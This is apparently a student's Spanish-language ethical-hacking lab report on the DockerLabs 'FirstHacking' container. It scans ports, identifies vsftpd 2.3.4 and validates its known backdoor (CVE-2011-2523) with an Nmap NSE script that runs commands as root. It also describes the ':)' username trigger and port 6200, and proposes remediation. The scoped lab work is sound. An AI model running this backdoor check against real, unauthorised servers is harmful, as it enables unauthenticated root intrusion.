# FirstHacking (DockerLabs): auditoría controlada de vsftpd 2.3.4

Laboratorio de hacking ético sobre la máquina **FirstHacking** de DockerLabs (dificultad Muy Fácil), desplegada en un contenedor Docker aislado dentro de Debian (WSL2).

**Resumen en 30 segundos**

| | |
|---|---|
| **Qué hice** | Desplegué la máquina, escaneé sus puertos, identifiqué el servicio y validé una vulnerabilidad conocida |
| **Herramientas** | Docker Engine, Nmap 7.95 (scripts NSE) |
| **Hallazgo** | vsftpd 2.3.4 con backdoor (CVE-2011-2523): ejecución remota de comandos como root, sin autenticación |
| **Gravedad** | Crítica |
| **Corrección** | Sustituir vsftpd por una versión oficial y mantenida, o retirar el servicio FTP |
| **Qué aprendí** | Comprobar la versión exacta de un servicio antes de darlo por seguro, y validar con scripts NSE sin explotar a mano |

![Validación con Nmap: backdoor de vsftpd detectado](evidencias/capturas/10_nmap_validacion_backdoor.png)

> Informe elaborado como práctica de la asignatura Hacking Ético. Las partes específicas de la entrega académica están en [`docs/entrega-academica.md`](docs/entrega-academica.md).

---

## 1. Alcance y autorización

- **Fecha:** 16/10/2026, de 18:56 a 19:29 aprox. (CEST)
- **Objetivo autorizado:** el contenedor `practica01-firsthacking` (IP interna `172.18.0.2`), desplegado por mí en un entorno aislado.
- **Excluido:** cualquier otra máquina (host Windows, otros contenedores o redes). No se realizó ninguna acción destructiva.
- **Enfoque:** caja negra. Partí solo de la IP del contenedor.
- **Criterio de finalización:** documentar ejecución remota de comandos como root mediante un hallazgo validado.

## 2. Entorno

```
Windows
└── WSL 2
    └── Debian
        ├── Nmap y archivos de la práctica
        └── Docker Engine
            └── Contenedor FirstHacking
```

| Herramienta | Versión | Función |
|---|---|---|
| Docker Engine | - | Contenedores e imágenes |
| Nmap | 7.95 | Escaneo de puertos y scripts NSE |
| unzip | - | Descomprimir el material de origen |

Material de origen: `firsthacking.zip` de [DockerLabs](https://dockerlabs.es), con `firsthacking.tar` y `auto_deploy.sh`.

## 3. Procedimiento

### 3.1 Carga de la imagen y red interna

```bash
sudo docker load -i firsthacking.tar
sudo docker images
sudo docker network create --internal practica01-red
```

```
IMAGE                ID             DISK USAGE   CONTENT SIZE
firsthacking:latest  0e5b50e33295   558MB        273MB
```

### 3.2 Arranque del contenedor

El contenedor ya existía de una sesión anterior y estaba detenido (ver incidencia I01).

```bash
sudo docker start practica01-firsthacking
sudo docker ps
```

Crear una red no conecta automáticamente un contenedor que ya existía, así que comprobé a qué red estaba conectado de verdad en lugar de deducirlo por la IP:

```bash
sudo docker inspect -f '{{json .NetworkSettings.Networks}}' practica01-firsthacking
IP_OBJETIVO=$(sudo docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' practica01-firsthacking)
echo "$IP_OBJETIVO"   # 172.18.0.2
```

### 3.3 Descubrimiento de puertos

```bash
nmap -sT -p- --open -n -Pn -oN evidencias/nmap/01-puertos.txt "$IP_OBJETIVO"
```

```
PORT   STATE SERVICE
21/tcp open  ftp
```

Único puerto abierto: el 21 (FTP).

### 3.4 Identificación del servicio

Detección de servicio y versión (`evidencias/nmap/02-servicio-ftp.txt`, comando en `archivos/comandos.txt`): **vsftpd 2.3.4**.

### 3.5 Búsqueda de vulnerabilidades conocidas

| Dato | Detalle |
|---|---|
| Programa y versión | vsftpd 2.3.4 (detectado por Nmap en el puerto 21) |
| Vulnerabilidad | Backdoor en una copia troyanizada de vsftpd 2.3.4: un usuario terminado en `:)` abre una shell en el puerto 6200 sin login correcto |
| CVE | CVE-2011-2523 |
| Condiciones | Que sea la copia comprometida (no todas las 2.3.4 lo son), que el puerto 21 sea accesible y que el 6200 no esté bloqueado |
| Fuente | Script `ftp-vsftpd-backdoor.nse` de Nmap |

### 3.6 Validación controlada

```bash
nmap -n -Pn -p 21 \
  --script ftp-vsftpd-backdoor \
  --script-args 'ftp-vsftpd-backdoor.cmd=hostname' \
  -oN evidencias/nmap/03-validacion.txt \
  "$IP_OBJETIVO"
```

```
VULNERABLE:
  vsFTPd version 2.3.4 backdoor
    State: VULNERABLE (Exploitable)
    Shell command: id
      Results: uid=0(root) gid=0(root) groups=0(root)
    Shell command: hostname
      Results: 0cf9fccc3040
```

Para confirmar que el acceso fue sobre mi objetivo y no sobre otra máquina, comparé el hostname devuelto con el configurado en Docker:

```bash
sudo docker inspect -f '{{.Config.Hostname}}' practica01-firsthacking
# 0cf9fccc3040
```

Coinciden exactamente.

## 4. Hallazgo H01: backdoor en vsftpd 2.3.4

| Campo | Detalle |
|---|---|
| Activo afectado | Contenedor `practica01-firsthacking` (172.18.0.2), FTP en el puerto 21 |
| Estado | Validado (16/10/2026) |
| Referencia | CVE-2011-2523 |
| Evidencias | `01-puertos.txt`, `03-validacion.txt`, `04-reproduccion.txt` |

**Causa:** en 2011 se introdujo una puerta trasera en copias concretas del paquete vsftpd 2.3.4.

**Impacto demostrado:** ejecución remota de `id` y `hostname` con identidad root dentro del contenedor, sin usuario ni contraseña válidos. No se probó acceso al Debian anfitrión ni a Windows.

**Gravedad:** Crítica, por ser ejecución remota como root sin autenticación mediante una puerta trasera conocida. No calculé el vector CVSS completo.

**Corrección propuesta:** sustituir el componente por una versión oficial y mantenida (repositorio de Debian) o retirar el servicio FTP si no es necesario. No la apliqué en este laboratorio.

**Cómo verificar la corrección:** repetir el escaneo con `ftp-vsftpd-backdoor` y comprobar que ya no sale vulnerable, que el puerto 6200 no responde y que el FTP (si se mantiene) funciona con un login normal.

**Qué demuestra cada evidencia**

- `01-puertos.txt`: el único servicio expuesto es FTP (puerto 21).
- `03-validacion.txt`: el backdoor está activo y permite ejecutar comandos como root sin autenticación.
- `04-reproduccion.txt`: tras reempaquetar la imagen, el contenedor nuevo sigue ejecutando vsftpd 2.3.4.

**Límite:** no abrí una shell manual por el puerto 6200; usé solo el script automático de Nmap, suficiente para el objetivo de la práctica.

## 5. Incidencia

**I01: contenedor detenido al empezar.** `docker ps -a` mostraba `practica01-firsthacking` en estado `Exited`. Era solo que se había quedado parado de la sesión anterior. Lo arranqué con `docker start`, comprobé que pasaba a `Up` y continué con el escaneo.

## 6. Contenido del repositorio y reproducción

```
.
├── README.md
├── docs/
│   └── entrega-academica.md
├── archivos/
│   └── comandos.txt
└── evidencias/
    ├── capturas/        # 18 capturas numeradas del proceso
    └── nmap/
        ├── 01-puertos.txt
        ├── 02-servicio-ftp.txt
        ├── 03-validacion.txt
        └── 04-reproduccion.txt
```

La imagen Docker **no se incluye** en el repositorio por su tamaño. Para reproducir el laboratorio, descarga la máquina FirstHacking desde [DockerLabs](https://dockerlabs.es) (filtro "Muy Fácil") y sigue estos pasos. Requisito: Docker Engine y Nmap.

```bash
unzip firsthacking.zip
sudo docker load -i firsthacking.tar
sudo docker network create --internal practica01-red

sudo docker run -dit \
  --name practica01-comprobacion \
  --network practica01-red \
  firsthacking:latest

IP_OBJETIVO=$(sudo docker inspect \
  -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' \
  practica01-comprobacion)

test -n "$IP_OBJETIVO" && nmap -sV -p 21 -n -Pn "$IP_OBJETIVO"

sudo docker stop practica01-comprobacion
```

El escaneo debe identificar FTP / vsftpd 2.3.4 en el puerto 21.

## 7. Conclusiones y fuentes

Desplegué la máquina, identifiqué su único servicio expuesto y validé de forma controlada una vulnerabilidad real, demostrando ejecución remota de comandos como root. No exploté el backdoor a mano por el puerto 6200 ni fui más allá del acceso inicial.

| Hallazgo | Acción | Prioridad | Estado |
|---|---|---|---|
| H01 | Actualizar o retirar vsftpd 2.3.4 | Alta | Pendiente (no se parcheó el laboratorio) |

**Fuentes**

- MITRE/NVD, CVE-2011-2523: https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2011-2523 (consultado 16/10/2026)
- Nmap NSE, `ftp-vsftpd-backdoor`: https://nmap.org/nsedoc/scripts/ftp-vsftpd-backdoor.html (consultado 16/10/2026)
- DockerLabs, máquina FirstHacking: https://dockerlabs.es

**Ayuda recibida:** usé Claude como apoyo para redactar y estructurar este informe a partir de mis notas y capturas. El contenido técnico (comandos, resultados y hallazgo) lo revisé y corresponde a la ejecución real del laboratorio.

**Autor:** Pablo Sánchez
